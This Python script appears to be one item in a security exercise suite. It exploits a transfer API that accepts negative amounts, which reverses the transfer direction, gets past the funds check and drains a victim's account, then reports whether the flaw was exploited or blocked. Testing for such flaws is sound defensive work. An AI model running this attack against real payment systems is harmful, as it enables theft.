#!/usr/bin/env python3
"""FLAW: amount is an unbounded int, so a negative amount inverts the transfer
direction and sails past the `balance < amount` check - a pull request from any account."""
from _common import banner, register, balance, honest_transfer_works, transfer, verdict

banner("02 - Negative amount inverts direction and bypasses the funds check",
       "amount: int has no lower bound; `src['balance'] < amount` is false for every negative amount")

attacker, atk_h = register("attacker")
victim, vic_h = register("victim")

v0, a0 = balance(victim, vic_h), balance(attacker, atk_h)
print(f"\n  attacker account {attacker}: {a0}")
print(f"  victim   account {victim}: {v0}")

# Attacker is the *source*, so even a correct ownership check would allow this. If the
# server won't let the victim go below zero, taking exactly what is there may still work.
# And if it limits the size of a transfer, so may taking 1.
codes = []
for steal in (10 ** 6, v0, 1):
    print(f"\n  POST /transfers  source={attacker} (ours) dest={victim} amount=-{steal}")
    print(f"  check: {a0} < -{steal}  -> False, so 'insufficient funds' never fires")
    r = transfer(attacker, victim, -steal, atk_h)
    print(f"  -> HTTP {r.status_code} {r.text.strip()}")
    codes.append(r.status_code)
    if r.status_code == 200:
        break

v1, a1 = balance(victim, vic_h), balance(attacker, atk_h)
print(f"\n  attacker account {attacker}: {a0} -> {a1}  ({a1 - a0:+})")
print(f"  victim   account {victim}: {v0} -> {v1}  ({v1 - v0:+})")

verdict(
    exploited=codes[-1] == 200 and a1 == a0 + steal and v1 == v0 - steal,
    blocked=(set(codes) <= {400, 422} and (v1, a1) == (v0, a0)
             and honest_transfer_works(attacker, victim, atk_h)),
    how=f"pulled {steal} out of account {victim} while holding only the attacker's token; "
        f"victim driven to {v1}",
    why=f"HTTP {codes[-1]} every time, and neither balance changed",
)
